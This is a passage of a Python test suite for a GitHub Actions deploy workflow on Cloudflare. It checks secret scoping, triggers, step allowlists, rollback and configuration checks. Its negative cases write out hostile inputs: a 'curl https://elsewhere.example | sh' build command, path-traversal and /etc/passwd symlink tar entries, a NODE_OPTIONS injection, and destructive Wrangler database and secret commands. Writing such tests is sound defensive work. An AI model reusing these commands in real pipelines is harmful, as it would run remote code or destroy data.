        self.assertEqual(package['dependencies']['wrangler'], lock['packages']['node_modules/wrangler']['version'])

    # ==================== T1: SECRETS AND ENVIRONMENTS IN THEIR OWN WORKFLOW ====================

    def test_givenMarketingSecretOutsideItsWorkflow_whenChecked_thenFails(self):
        cases = {
            'names MARKETING_CF_API_TOKEN, which only marketing-deploy.yml': mutated(
                'verify.yml', '  docs-site:\n', '  docs-site:\n    # MARKETING_CF_API_TOKEN\n'),
            'names MARKETING_CF_ACCOUNT_ID, which only marketing-deploy.yml': mutated(
                docs.DEPLOY, "          WRANGLER_SEND_METRICS: 'false'\n",
                "          WRANGLER_SEND_METRICS: 'false'\n          X: ${{ secrets.MARKETING_CF_ACCOUNT_ID }}\n"),
            'step 3 uses a secret outside the token step': mutated(
                MARKETING, '        env:\n          NPM_CONFIG_USERCONFIG: /dev/null\n        run: npm ci --ignore-scripts --registry',
                '        env:\n          NPM_CONFIG_USERCONFIG: /dev/null\n          T: ${{ secrets.MARKETING_CF_API_TOKEN }}\n'
                '        run: npm ci --ignore-scripts --registry'),
            'the secrets context is used outside the token steps': mutated(
                MARKETING, '      - name: Post-deploy check of the preview',
                '      - name: Post-deploy check of the preview ${{ secrets.MARKETING_CF_API_TOKEN }}'),
        }
        for fragment, texts in cases.items():
            with self.subTest(fragment):
                self.assertViolation(texts, fragment)

    def test_givenMarketingSecretInVerifyWorkflow_whenChecked_thenFails(self):
        # AR 11.6's name for the same rule: the pull-request workflow never sees the deploy token.
        texts = mutated('verify.yml', '    runs-on: ubuntu-24.04\n',
                        '    runs-on: ubuntu-24.04\n    env:\n      T: ${{ secrets.MARKETING_CF_API_TOKEN }}\n')
        self.assertViolation(texts, 'verify.yml: names MARKETING_CF_API_TOKEN')

    def test_givenDocsEnvironmentInMarketingWorkflow_whenChecked_thenFails(self):
        cases = {
            'names docs-prod, which only docs-deploy.yml': mutated(MARKETING, '    environment: marketing-prod\n', '    environment: docs-prod\n'),
            'names CLOUDFLARE_API_TOKEN, which only docs-deploy.yml': mutated(
                MARKETING, '          CLOUDFLARE_API_TOKEN: ${{ secrets.MARKETING_CF_API_TOKEN }}\n',
                '          CLOUDFLARE_API_TOKEN: ${{ secrets.CLOUDFLARE_API_TOKEN }}\n'),
            'names marketing-prod, which only marketing-deploy.yml': mutated(
                docs.DEPLOY, '    environment: docs-prod\n', '    environment: marketing-prod\n'),
        }
        for fragment, texts in cases.items():
            with self.subTest(fragment):
                self.assertViolation(texts, fragment)

    def test_givenEnvironmentDeclaredElsewhereOrNotLiteral_whenChecked_thenFails(self):
        cases = {
            'environment marketing-prod outside its own workflow': mutated(
                'nightly.yml', '    runs-on: ubuntu-24.04\n', '    environment: marketing-prod\n    runs-on: ubuntu-24.04\n'),
            'environment is not a literal name': mutated(MARKETING, '    environment: marketing-prod\n', '    environment: ${{ vars.X }}\n'),
            'the jobs with an environment are': mutated(MARKETING, '  check-preview:\n    needs: [guard, build, deploy-preview]\n',
                                                         '  check-preview:\n    environment: marketing-prod\n    needs: [guard, build, deploy-preview]\n'),
        }
        for fragment, texts in cases.items():
            with self.subTest(fragment):
                self.assertViolation(texts, fragment)

    # ==================== T2: TRIGGER, PERMISSIONS AND TOP LEVEL ====================

    def test_givenMarketingDeployWithPushTrigger_whenChecked_thenFails(self):
        dispatch = 'on:\n  workflow_dispatch:\n'
        cases = {
            'push block': mutated(MARKETING, dispatch, 'on:\n  push:\n    branches: [main]\n  workflow_dispatch:\n'),
            'flow sequence': mutated(MARKETING, dispatch, 'on: [push, workflow_dispatch]\nx:\n  workflow_dispatch:\n'),
            'pull_request_target': mutated(MARKETING, dispatch, 'on:\n  pull_request_target:\n  workflow_dispatch:\n'),
            'workflow_call': mutated(MARKETING, dispatch, 'on:\n  workflow_call:\n  workflow_dispatch:\n'),
            'workflow_run': mutated(MARKETING, dispatch, 'on:\n  workflow_run:\n    workflows: [Verify]\n  workflow_dispatch:\n'),
        }
        for form, texts in cases.items():
            with self.subTest(form):
                self.assertViolation(texts, 'expected exactly workflow_dispatch')

    def test_givenWiderPermissionsOrAnotherTopLevelKey_whenChecked_thenFails(self):
        cases = {
            'the top-level permissions are not {}': mutated(MARKETING, 'permissions: {}\n', 'permissions:\n  contents: read\n'),
            'deploy-preview has permissions': mutated(MARKETING, '    environment: marketing-prod\n    permissions:\n      contents: read\n',
                                                      '    environment: marketing-prod\n    permissions:\n      contents: write\n'),
            'build has permissions': mutated(MARKETING, '    timeout-minutes: 30\n    permissions:\n      contents: read\n',
                                             '    timeout-minutes: 30\n    permissions:\n      contents: read\n      id-token: write\n'),
            'top-level keys': mutated(MARKETING, 'permissions: {}\n', 'permissions: {}\nenv:\n  X: y\n'),
        }
        for fragment, texts in cases.items():
            with self.subTest(fragment):
                self.assertViolation(texts, fragment)

    # ==================== T3: THE DEPLOY JOBS AND THE JOB GRAPH ====================

    def test_givenDeployJobWithoutItsConditionOrNeeds_whenChecked_thenFails(self):
        cases = {
            'deploy-production if: is not exactly the deploy condition': mutated(
                MARKETING, " && needs.guard.outputs.production == 'true'\n", '\n'),
            'rollback-production if: is not exactly the deploy condition': mutated(
                MARKETING, "needs.check-production.result == 'failure'", "needs.check-production.result != 'success'"),
            'deploy-production needs': mutated(MARKETING, '    needs: [guard, build, check-preview]\n', '    needs: [guard, build]\n'),
            'check-production needs': mutated(MARKETING, '    needs: [guard, build, deploy-production]\n', '    needs: [guard, build]\n'),
        }
        for fragment, texts in cases.items():
            with self.subTest(fragment):
                self.assertViolation(texts, fragment)

    # ==================== T4: THE STEP ALLOWLIST ====================

    def test_givenDeployJobRunningNpmScript_whenChecked_thenFails(self):
        install = '        run: npm ci --ignore-scripts --registry=https://registry.npmjs.org/\n'
        token = '          run_wrangler deploy --config wrangler.json --message "marketing-site $SITE_SHA" --no-autoconfig || fail'
        cases = {
            'step 3 is not exactly': mutated(MARKETING, install, '        run: npm ci --registry=https://registry.npmjs.org/\n'),
            'an interpreter, an npm script or a repository path: npm': mutated(
                MARKETING, token, '          npm run deploy\n' + token),
            'an interpreter, an npm script or a repository path: npx': mutated(
                MARKETING, token, '          npx wrangler deploy\n' + token),
            'an interpreter, an npm script or a repository path: node': mutated(
                MARKETING, '          fail() { echo "::error::configuration: $1"; exit 1; }\n',
                '          node marketing-site/scripts/wrangler-config.ts\n          fail() { echo "::error::configuration: $1"; exit 1; }\n'),
            'steps, the allowlist has exactly': mutated(
                MARKETING, '      - name: Fill in the preview database id and check the preview configuration\n',
                '      - name: Build\n        run: npm run build\n      - name: Fill in the preview database id and check the preview configuration\n'),
        }
        for fragment, texts in cases.items():
            with self.subTest(fragment):
                self.assertViolation(texts, fragment)

    def test_givenDeployStepChangedOrStatePassedBetweenSteps_whenChecked_thenFails(self):
        cases = {
            'step 7 is not exactly the reviewed script': mutated(
                MARKETING, '          echo "deploy-preview: deployed', '          echo "deploy-preview: done; deployed'),
            'uses GITHUB_ENV': mutated(MARKETING, '          echo "::add-mask::$D1_DATABASE_ID"\n',
                                       '          echo "::add-mask::$D1_DATABASE_ID"\n          echo "X=1" >> "$GITHUB_ENV"\n'),
            'step 7 env is not exactly': mutated(MARKETING, "          WRANGLER_SEND_METRICS: 'false'\n          WORKER_DIR",
                                                 "          WRANGLER_SEND_METRICS: 'false'\n          NODE_OPTIONS: --require=x\n          WORKER_DIR"),
            'does not set WRANGLER_SEND_METRICS to false': mutated(
                MARKETING, "          WRANGLER_SEND_METRICS: 'false'\n          WORKER_DIR: ${{ runner.temp }}/marketing-worker\n          SITE_SHA: ${{ needs.guard.outputs.site_sha }}\n          ORIGIN",
                "          WRANGLER_SEND_METRICS: 'true'\n          WORKER_DIR: ${{ runner.temp }}/marketing-worker\n          SITE_SHA: ${{ needs.guard.outputs.site_sha }}\n          ORIGIN"),
            'is not exactly actions/checkout': mutated(MARKETING, '          sparse-checkout: marketing-site/deploy\n', '          sparse-checkout: marketing-site\n'),
            'a checkout of': mutated(MARKETING, '          ref: ${{ github.sha }}\n          sparse-checkout', '          ref: ${{ github.event.inputs.ref }}\n          sparse-checkout'),
            'a download step reads another run': mutated(MARKETING, '          name: marketing-deploy\n          path: ${{ runner.temp }}/marketing-deploy\n',
                                                          '          name: marketing-deploy\n          path: ${{ runner.temp }}/marketing-deploy\n          run-id: 1\n'),
            'is not pinned by a full commit SHA': mutated(MARKETING, 'actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce', 'actions/setup-node@v7'),
            'an expression inside run:': mutated(MARKETING, '          echo "::add-mask::$D1_DATABASE_ID"\n',
                                                 '          echo "::add-mask::${{ vars.MARKETING_PREVIEW_D1_DATABASE_ID }}"\n'),
        }
        for fragment, texts in cases.items():
            with self.subTest(fragment):
                self.assertViolation(texts, fragment)

    def test_givenD1OrSecretWritingWranglerCommand_whenChecked_thenFails(self):
        # A database is never changed or rolled back by the workflow (MW-D25), and no job writes a secret.
        token = '          run_wrangler deploy --config wrangler.json --message "marketing-site $SITE_SHA" --no-autoconfig || fail'
        for command in ('d1 migrations apply waitlist-preview --remote', 'd1 execute waitlist --remote --command "DELETE FROM x"',
                        'secret put MAINTENANCE_MODE', 'secret delete CAPTURE_KEYS', 'versions secret put X', 'delete --name marketing'):
            with self.subTest(command):
                self.assertViolation(mutated(MARKETING, token, f'          "$wrangler" {command}\n' + token), 'a forbidden Wrangler command')
                self.assertViolation(mutated(MARKETING, token, f'          run_wrangler {command}\n' + token), 'a forbidden Wrangler command')

    def test_givenCloudflareVariableOutsideATokenStep_whenChecked_thenFails(self):
        texts = mutated(MARKETING, '          PREVIEW_ORIGIN: ${{ needs.guard.outputs.preview_origin }}\n          MARKETING_DEPLOY_CHECK_DIR',
                        '          PREVIEW_ORIGIN: ${{ needs.guard.outputs.preview_origin }}\n          CLOUDFLARE_ACCOUNT_ID: x\n          MARKETING_DEPLOY_CHECK_DIR')
        self.assertViolation(texts, 'names a Cloudflare variable outside a token step')

    def test_givenYamlFormTheReaderCouldMisread_whenChecked_thenFailsClosed(self):
        cases = {
            'a tab': mutated(MARKETING, '    runs-on: ubuntu-24.04\n', '\truns-on: ubuntu-24.04\n'),
            'an anchor, alias or tag': mutated(MARKETING, '    timeout-minutes: 5\n', '    timeout-minutes: &t 5\n'),
            'a flow mapping': mutated(MARKETING, '    permissions:\n      contents: read\n    outputs:\n      site_sha',
                                      '    permissions: {contents: write}\n    outputs:\n      site_sha'),
        }
        for fragment, texts in cases.items():
            with self.subTest(fragment):
                self.assertViolation(texts, fragment)

    # ==================== THE TOKEN STEPS: ROLLBACK, FIRST DEPLOYMENT, REFUSALS ====================

    def test_givenFailingPostDeployCheck_whenDeploying_thenRolledBackAutomatically(self):
        harness = TokenStepHarness(self)

        # When: the version served before was healthy, the new one fails its health check
        run = harness.run('deploy-production', serving=OLD, secrets=PRODUCTION_SECRETS, health={OLD: 'ok', NEW: 'schema'})

        # Then: rolled back at once, to the recorded version, and the job fails
        self.assertEqual(1, run.status, run.output)
        self.assertIn(f'rollback {OLD} --config wrangler.json', ' '.join(run.wrangler))
        self.assertIn(f'rolled back to {OLD} (serving now: {OLD}; health now: ok)', run.output)
        self.assertEqual(OLD, (harness.state / 'serving').read_text().strip())
        self.assertEqual({'previous_version': OLD, 'rollback_target': OLD, 'production_origin': 'https://final.example', 'deployed_version': NEW}, run.outputs)
        self.assertNoSecretPrinted(run)

        # And when check-production fails later, rollback-production rolls back to the recorded target
        (harness.state / 'serving').write_text(NEW)
        rollback = harness.run('rollback-production', serving=NEW, health={OLD: 'ok', NEW: 'ok'})
        self.assertEqual(0, rollback.status, rollback.output)
        self.assertEqual(['deployments status --name marketing --json',
                          f'rollback {OLD} --name marketing --message automatic: check-production failed after {"c" * 40} --yes',
                          'deployments status --name marketing --json'], rollback.wrangler)
        self.assertIn('serves all traffic and is healthy; no database content was changed', rollback.output)
        self.assertNoSecretPrinted(rollback)

        # And the workflow starts rollback-production exactly when check-production failed after a deploy
        job = reader.load(MARKETING).jobs['rollback-production']
        self.assertIn("needs.deploy-production.result == 'success' && needs.check-production.result == 'failure'", job.condition)
        self.assertTrue(job.condition.startswith('always()'))

    def test_givenDeployCommandFailingAfterTheNewVersionServes_whenDeploying_thenRolledBack(self):
        run = TokenStepHarness(self).run('deploy-production', secrets=PRODUCTION_SECRETS, health={OLD: 'ok', NEW: 'ok'},
                                         env={'STUB_DEPLOY': 'fail-after'})
        self.assertEqual(1, run.status)
        self.assertIn('failed its check (deploy command failed); rolled back to', run.output)

    def test_givenPreviousVersionNotHealthyAgainstTheAppliedSchema_whenNewVersionFails_thenNoRollbackAndFixForward(self):
        for before in ('schema', 'down'):
            with self.subTest(before):
                # When
                run = TokenStepHarness(self).run('deploy-production', secrets=PRODUCTION_SECRETS, health={OLD: before, NEW: 'down'})

                # Then: the previous version would not run against the schema, so it is no rollback target
                self.assertEqual(1, run.status)
                self.assertFalse(any(call.startswith('rollback') for call in run.wrangler), run.wrangler)
                self.assertIn(f'was not healthy against the applied schema ({before}), so it is no rollback target: fix forward', run.output)
                self.assertEqual('none', run.outputs['rollback_target'])

        rollback = TokenStepHarness(self).run('rollback-production', serving=NEW, env={'ROLLBACK_TARGET': 'none'})
        self.assertEqual(1, rollback.status)
        self.assertEqual([], rollback.wrangler)
        self.assertIn('is no rollback target: fix forward', rollback.output)

    def test_givenHealthyNewVersion_whenDeploying_thenNoRollback(self):
        run = TokenStepHarness(self).run('deploy-production', secrets=PRODUCTION_SECRETS, health={OLD: 'ok', NEW: 'ok'})
        self.assertEqual(0, run.status, run.output)
        self.assertFalse(any(call.startswith('rollback') for call in run.wrangler))
        self.assertIn(f'health ok; rollback target {OLD}', run.output)

    def test_givenFirstProductionDeploymentFailing_whenDeploying_thenNothingRolledBackAndTheInstructions(self):
        harness = TokenStepHarness(self)
        # When: no Worker yet, the first deployment, and the new version fails
        run = harness.run('deploy-production', serving='none', health={NEW: 'down'}, env={'FIRST_DEPLOYMENT': 'production'},
                          secrets=PRODUCTION_SECRETS)

        # Then
        self.assertEqual(1, run.status)
        self.assertFalse(any(call.startswith('rollback') for call in run.wrangler))
        self.assertIn('the first production deployment failed its check (down) and there is no earlier version, so nothing is rolled back', run.output)
        self.assertEqual({'previous_version': 'none', 'rollback_target': 'none', 'production_origin': 'https://final.example', 'deployed_version': NEW}, run.outputs)
        later = harness.run('rollback-production', serving=NEW, env={'PREVIOUS_VERSION': 'none', 'ROLLBACK_TARGET': 'none'})
        self.assertEqual(1, later.status)
        self.assertEqual([], later.wrangler)
        self.assertIn('there is no earlier version, so nothing is rolled back', later.output)

    def test_givenFirstPreviewDeploymentWithoutSecrets_whenDeploying_thenFailsClosedWithTheInstructions(self):
        # When: the first deployment creates the Worker, which has no secrets yet
        run = TokenStepHarness(self).run('deploy-preview', serving='none', env={'FIRST_DEPLOYMENT': 'preview'})

        # Then
        self.assertEqual(1, run.status)
        self.assertIn('first deployment: no earlier marketing-site version to roll back to', run.output)
        self.assertIn('It fails closed (its API answers 503)', run.output)
        self.assertIn('then dispatch again with first_deployment none. Nothing was rolled back', run.output)
        self.assertNoSecretPrinted(run)

    def test_givenFirstPreviewDeploymentAfterTheSecrets_whenDeploying_thenDeployed(self):
        # The maintainer set the secrets first (wrangler secret put creates a placeholder Worker, not healthy).
        run = TokenStepHarness(self).run('deploy-preview', serving=OLD, secrets=PREVIEW_SECRETS, health={OLD: 'down'},
                                         env={'FIRST_DEPLOYMENT': 'preview'})
        self.assertEqual(0, run.status, run.output)
        self.assertIn('every secret name present', run.output)

    def test_givenNoWorkerWithoutTheFirstDeploymentInput_whenDeploying_thenRefusedBeforeAnyDeploy(self):
        for job, secrets in (('deploy-preview', PREVIEW_SECRETS), ('deploy-production', PRODUCTION_SECRETS)):
            with self.subTest(job):
                run = TokenStepHarness(self).run(job, serving='none', secrets=secrets)
                self.assertEqual(1, run.status)
                self.assertIn('has no deployment yet: dispatch with first_deployment', run.output)
                self.assertFalse(any(call.startswith('deploy --config') for call in run.wrangler))

    def test_givenFirstDeploymentInputWhileAHealthyVersionServes_whenDeploying_thenRefused(self):
        for job, first in (('deploy-preview', 'preview'), ('deploy-production', 'production')):
            with self.subTest(job):
                run = TokenStepHarness(self).run(job, secrets=PREVIEW_SECRETS, health={OLD: 'ok'}, env={'FIRST_DEPLOYMENT': first})
                self.assertEqual(1, run.status)
                self.assertIn(f'first_deployment is {first}, but', run.output)
                self.assertFalse(any(call.startswith('deploy --config') for call in run.wrangler))

    def test_givenUnreadableServingVersion_whenDeploying_thenRefusedAndWranglersMessageNotPrinted(self):
        for mode in ('error', 'garbage'):
            for job in ('deploy-preview', 'deploy-production'):
                with self.subTest(job=job, mode=mode):
                    run = TokenStepHarness(self).run(job, secrets=PREVIEW_SECRETS, env={'STUB_STATUS': mode})
                    self.assertEqual(1, run.status)
                    self.assertIn('could not be read; nothing was deployed', run.output)
                    self.assertFalse(any(call.startswith('deploy --config') for call in run.wrangler))
                    self.assertNoSecretPrinted(run)

    def test_givenProductionInMaintenanceMode_whenDeploying_thenRefused(self):
        run = TokenStepHarness(self).run('deploy-production', secrets=PRODUCTION_SECRETS, health={OLD: 'maintenance'})
        self.assertEqual(1, run.status)
        self.assertIn('production is in maintenance mode', run.output)
        self.assertFalse(any(call.startswith('deploy --config') for call in run.wrangler))

    def test_givenPreviewOnlyOrUnlistedSecretOnProduction_whenDeploying_thenRefused(self):
        cases = {
            'it holds CAPTURE_KEYS, the preview-only capture ring': PRODUCTION_SECRETS + ('CAPTURE_KEYS',),
            'it lacks the secrets TURNSTILE_SECRET': PRODUCTION_SECRETS[:-1],
            'it holds secrets outside the reviewed list: SENDGRID_API_KEY': PRODUCTION_SECRETS + ('SENDGRID_API_KEY',),
            **{f'it lacks the secrets {name}': tuple(secret for secret in PRODUCTION_SECRETS if secret != name) for name in MAIL_SECRETS},
        }
        for fragment, secrets in cases.items():
            with self.subTest(fragment):
                run = TokenStepHarness(self).run('deploy-production', secrets=secrets, health={OLD: 'ok'})
                self.assertEqual(1, run.status)
                self.assertIn(fragment, run.output)
                self.assertFalse(any(call.startswith('deploy --config') for call in run.wrangler))

    def test_givenMailProviderOrMissingSecretOnThePreview_whenDeploying_thenRefusedBeforeAnyDeploy(self):
        cases = {
            **{f'it holds secrets the preview may not hold: {name}': PREVIEW_SECRETS + (name,) for name in MAIL_SECRETS},
            'it lacks the secrets CAPTURE_KEYS': PREVIEW_SECRETS[1:],
        }
        for fragment, secrets in cases.items():
            with self.subTest(fragment):
                run = TokenStepHarness(self).run('deploy-preview', secrets=secrets, health={OLD: 'ok'})
                self.assertEqual(1, run.status)
                self.assertIn(fragment, run.output)
                self.assertFalse(any(call.startswith('deploy --config') for call in run.wrangler))

    def test_givenRollbackThatDoesNotTakeOrComesBackUnhealthy_whenRollingBack_thenFails(self):
        noop = TokenStepHarness(self).run('rollback-production', serving=NEW, health={OLD: 'ok', NEW: 'down'}, env={'STUB_ROLLBACK': 'noop'})
        self.assertEqual(1, noop.status)
        self.assertIn(f'the rollback to {OLD} did not take: production serves {NEW}', noop.output)
        unhealthy = TokenStepHarness(self).run('rollback-production', serving=NEW, health={OLD: 'schema', NEW: 'down'})
        self.assertEqual(1, unhealthy.status)
        self.assertIn('but its health is not ok against the applied schema; set MAINTENANCE_MODE=on', unhealthy.output)

    def test_givenEveryTokenStepRun_whenFinished_thenNoD1CommandAndNoSecretValuePrinted(self):
        harness = TokenStepHarness(self)
        runs = [
            harness.run('deploy-preview', secrets=PREVIEW_SECRETS, health={OLD: 'ok', NEW: 'ok'}),
            harness.run('deploy-production', secrets=PRODUCTION_SECRETS, health={OLD: 'ok', NEW: 'down'}),
            harness.run('rollback-production', serving=NEW, health={OLD: 'ok'}),
        ]
        for run in runs:
            self.assertNoSecretPrinted(run)
            self.assertFalse(any(re.match(r'(?:d1|secret (?:put|delete)|delete)\b', call) for call in run.wrangler), run.wrangler)
            # Every curl reads no ~/.curlrc, follows no redirect and talks HTTPS only.
            for call in run.calls:
                if call.startswith('curl '):
                    self.assertIn("--disable --silent --proto =https --max-redirs 0 --user-agent marketing-deploy/1 (health probe)", call)

    def test_givenProductionChangedAfterTheDeploy_whenRollingBack_thenRefusedWithoutARollback(self):
        # A secret put (MAINTENANCE_MODE=on) or another deployment after this run's deploy is a new version:
        # Wrangler's rollback in CI would accept the "secrets have changed" prompt and undo it.
        third = '33333333-3333-4333-8333-333333333333'
        for serving, recorded in ((third, NEW), (NEW, 'unknown')):
            with self.subTest(serving=serving, recorded=recorded):
                run = TokenStepHarness(self).run('rollback-production', serving=serving, health={OLD: 'ok', third: 'maintenance'},
                                                 env={'DEPLOYED_VERSION': recorded})
                self.assertEqual(1, run.status)
                self.assertFalse(any(call.startswith('rollback') for call in run.wrangler), run.wrangler)
                self.assertIn('nothing is rolled back automatically', run.output)

    def test_givenWranglerAuthenticationErrorOnDeploy_whenDeploying_thenNoAccountOrAddressPrinted(self):
        for job, secrets in (('deploy-preview', PREVIEW_SECRETS), ('deploy-production', PRODUCTION_SECRETS)):
            with self.subTest(job):
                run = TokenStepHarness(self).run(job, secrets=secrets, health={OLD: 'ok'}, env={'STUB_DEPLOY': 'fail-auth'})
                self.assertEqual(1, run.status)
                self.assertIn('Authentication error [code: 10000]', run.output)
                self.assertIn('/accounts/***/', run.output)
                self.assertNoSecretPrinted(run)

    def test_givenTransientProbeFailureBeforeTheDeploy_whenDeploying_thenTheRollbackTargetIsKept(self):
        run = TokenStepHarness(self).run('deploy-production', secrets=PRODUCTION_SECRETS, health={OLD: 'ok', NEW: 'down'},
                                         env={'STUB_CURL_FAILURES': '2'})
        self.assertEqual(OLD, run.outputs['rollback_target'])
        self.assertIn(f'rolled back to {OLD}', run.output)

    def test_givenNewVersionHealthyOnlyNowAndThen_whenDeploying_thenRolledBack(self):
        # While a deployment propagates, one healthy answer may come from the version served before.
        run = TokenStepHarness(self).run('deploy-production', secrets=PRODUCTION_SECRETS,
                                         health={OLD: 'ok', NEW: 'ok,schema,ok,schema,ok,schema,ok,ok'})
        self.assertEqual(1, run.status)
        self.assertIn('failed its check (not healthy three times in a row); rolled back to', run.output)

    # ==================== THE UNPACK AND CONFIGURATION STEPS ====================

    def test_givenArtefactOutsideItsLayout_whenUnpackStepRuns_thenRefused(self):
        good = {'site/index.html': b'<!doctype html>', 'site/_headers': b'/*\n', 'worker/index.js': b'export default {}',
                'wrangler.preview.json': b'{}'}
        cases = {
            'a symbolic link': (good, [('site/link', 'symlink')]),
            'a path outside': ({**good, '../escape': b'x'}, []),
            'an unexpected entry': ({**good, 'run.sh': b'x'}, []),
            "a site/_worker.js": ({**good, 'site/_worker.js': b'x'}, []),
            'a site/functions tree': ({**good, 'site/functions/a.js': b'x'}, []),
            'a site/_redirects': ({**good, 'site/_redirects': b'/ https://elsewhere.example 302'}, []),
            'a nested .env': ({**good, 'site/a/.env.local': b'x'}, []),
            'no Worker': ({key: value for key, value in good.items() if key != 'worker/index.js'}, []),
        }
        for job in ('deploy-preview', 'deploy-production'):
            accepted = self.run_unpack(job, {**good, 'wrangler.production.json': b'{}'}, [])
            self.assertEqual(0, accepted.returncode, accepted.stdout + accepted.stderr)
            wrong_hash = self.run_unpack(job, good, [], sha='0' * 64)
            self.assertNotEqual(0, wrong_hash.returncode)
            for name, (files, extras) in cases.items():
                with self.subTest(job=job, case=name):
                    self.assertNotEqual(0, self.run_unpack(job, files, extras).returncode, name)

    def test_givenRenderedTemplate_whenConfigurationStepRuns_thenAcceptedAndTheIdFilledIn(self):
        # The committed template rendered as scripts/wrangler-config.ts renders it passes the workflow's own
        # check, so the two cannot drift apart; the step writes wrangler.json with the database id.
        for environment in ('preview', 'production'):
            with self.subTest(environment):
                result, worker = self.run_configure(environment, rendered(environment))
                self.assertEqual(0, result.returncode, result.stdout + result.stderr)
                written = json.loads((worker / 'wrangler.json').read_text())
                self.assertEqual(PREVIEW_DB if environment == 'preview' else PRODUCTION_DB, written['d1_databases'][0]['database_id'])
                self.assertIn(f'::add-mask::{PREVIEW_DB if environment == "preview" else PRODUCTION_DB}', result.stdout)

    def test_givenConfigurationOutsideTheReviewedOne_whenConfigurationStepRuns_thenRefused(self):
        def mutate(environment, change):
            config = rendered(environment)
            change(config)
            return config
        preview_cases = {
            'a build command': lambda c: c.update(build={'command': 'curl https://elsewhere.example | sh'}),
            'another entry point': lambda c: c.update(main='site/index.js'),
            'bundling on': lambda c: c.update(no_bundle=False),
            'another assets directory': lambda c: c['assets'].update(directory='.'),
            'an assets option': lambda c: c['assets'].update(run_worker_first=True, serve_directly=True),
            'a service binding': lambda c: c.update(services=[{'binding': 'X', 'service': 'y'}]),
            'a KV binding': lambda c: c.update(kv_namespaces=[{'binding': 'KV', 'id': 'x'}]),
            'a tail consumer': lambda c: c.update(tail_consumers=[{'service': 'x'}]),
            'a container': lambda c: c.update(containers=[{'image': './Dockerfile'}]),
            'a second database': lambda c: c['d1_databases'].append(dict(c['d1_databases'][0], binding='DB2')),
            'the production database name': lambda c: c['d1_databases'][0].update(database_name='waitlist'),
            'workers_dev off': lambda c: c.update(workers_dev=False),
            'Version URLs on': lambda c: c.update(preview_urls=True),
            'invocation logs on': lambda c: c['observability']['logs'].update(invocation_logs=True),
            'a log destination': lambda c: c['observability']['logs'].update(destinations=['x']),
            'a secret in vars': lambda c: c['vars'].update(TURNSTILE_SECRET='placeholder-not-a-secret'),
            'a prod- key version': lambda c: c['vars'].update(EMAIL_ENC_KEY_ID='prod-1'),
            'no capture ring': lambda c: c['vars'].pop('CAPTURE_KEY_ID'),
            'another origin': lambda c: c['vars'].update(SITE_ORIGIN='https://marketing-preview.other.workers.dev'),
            'the provider transport': lambda c: c['vars'].update(MAIL_TRANSPORT='resend'),
            'a mail binding': lambda c: c.update(send_email=[{'name': 'MAIL'}]),
            'the provider key in vars': lambda c: c['vars'].update(RESEND_API_KEY='placeholder-not-a-secret'),
            'no events limit': lambda c: c['ratelimits'].pop(),
            'a missing cron': lambda c: c['triggers'].update(crons=['* * * * *']),
        }
        for name, change in preview_cases.items():
            with self.subTest(environment='preview', case=name):
                result, _ = self.run_configure('preview', mutate('preview', change))
                self.assertNotEqual(0, result.returncode, name)
                self.assertIn('the preview configuration is not the reviewed one', result.stdout)
        production_cases = {
            'a build command': lambda c: c.update(build={'command': 'id'}),
            'workers_dev on': lambda c: c.update(workers_dev=True),
            'Version URLs on': lambda c: c.update(preview_urls=True),
            'the capture key id': lambda c: c['vars'].update(CAPTURE_KEY_ID='prod-1'),
            'a prev- key version': lambda c: c['vars'].update(MANAGE_LINK_KEY_ID='prev-1'),
            'a Turnstile test sitekey': lambda c: c['vars'].update(TURNSTILE_SITEKEY='1x00000000000000000000AA'),
            'a Turnstile test secret in vars': lambda c: c['vars'].update(X='2x0000000000000000000000000000000AA'),
            'the preview database name': lambda c: c['d1_databases'][0].update(database_name='waitlist-preview'),
            'the capture transport': lambda c: c['vars'].update(MAIL_TRANSPORT='capture'),
            'the challenge stub': lambda c: c['vars'].update(CHALLENGE_VERIFIER='stub'),
            'a placeholder origin': lambda c: c['vars'].update(SITE_ORIGIN='https://marketing-site.invalid'),
            'a mail binding': lambda c: c.update(send_email=[{'name': 'MAIL'}]),
            'another provider address': lambda c: c['vars'].update(RESEND_BASE_URL='https://elsewhere.example'),
            **{f'{name} in vars': (lambda c, name=name: c['vars'].update({name: 'placeholder-not-a-secret'})) for name in MAIL_SECRETS},
        }
        for name, change in production_cases.items():
            with self.subTest(environment='production', case=name):
                result, _ = self.run_configure('production', mutate('production', change))
                self.assertNotEqual(0, result.returncode, name)
                self.assertIn('the production configuration is not the reviewed one', result.stdout)
        shared, _ = self.run_configure('production', rendered('production'), env={'D1_DATABASE_ID': PREVIEW_DB})
        self.assertIn('production and the preview must never share a database', shared.stdout)
        not_an_id, _ = self.run_configure('preview', rendered('preview'), env={'D1_DATABASE_ID': 'waitlist-preview'})
        self.assertIn('is not a D1 database id', not_an_id.stdout)

    def run_unpack(self, job, files, extras, sha=None):
        root = Path(tempfile.mkdtemp())
        self.addCleanup(lambda: subprocess.run(['rm', '-rf', str(root)], check=False))
        (root / 'marketing-deploy').mkdir()
        archive = root / 'marketing-deploy' / 'marketing-deploy.tar'
        with tarfile.open(archive, 'w', format=tarfile.USTAR_FORMAT) as tar:
            for name, data in files.items():
                info = tarfile.TarInfo(name)
                info.size = len(data)
                tar.addfile(info, io.BytesIO(data))
            for name, kind in extras:
                info = tarfile.TarInfo(name)
                info.type = tarfile.SYMTYPE
                info.linkname = '/etc/passwd'
                tar.addfile(info)
        digest = sha or hashlib.sha256(archive.read_bytes()).hexdigest()
        script = reader.load(MARKETING).jobs[job].steps[4].run
        return subprocess.run(['bash', '-c', script], env={'PATH': os.environ['PATH'], 'RUNNER_TEMP': str(root), 'ARTEFACT_SHA256': digest},
                              capture_output=True, text=True, timeout=60)

    def run_configure(self, environment, config, env=None):
        root = Path(tempfile.mkdtemp())
        self.addCleanup(lambda: subprocess.run(['rm', '-rf', str(root)], check=False))
        worker = root / 'marketing-worker'
        worker.mkdir()
        (worker / f'wrangler.{environment}.json').write_text(json.dumps(config))
        job = 'deploy-preview' if environment == 'preview' else 'deploy-production'
        script = reader.load(MARKETING).jobs[job].steps[5].run
        variables = {'PATH': os.environ['PATH'], 'RUNNER_TEMP': str(root)}
        variables.update({'D1_DATABASE_ID': PREVIEW_DB, 'PREVIEW_ORIGIN': PREVIEW_ORIGIN} if environment == 'preview'
                         else {'D1_DATABASE_ID': PRODUCTION_DB, 'PREVIEW_D1_DATABASE_ID': PREVIEW_DB})
        variables.update(env or {})
        return subprocess.run(['bash', '-c', script], env=variables, capture_output=True, text=True, timeout=60), worker


if __name__ == '__main__':
    unittest.main()
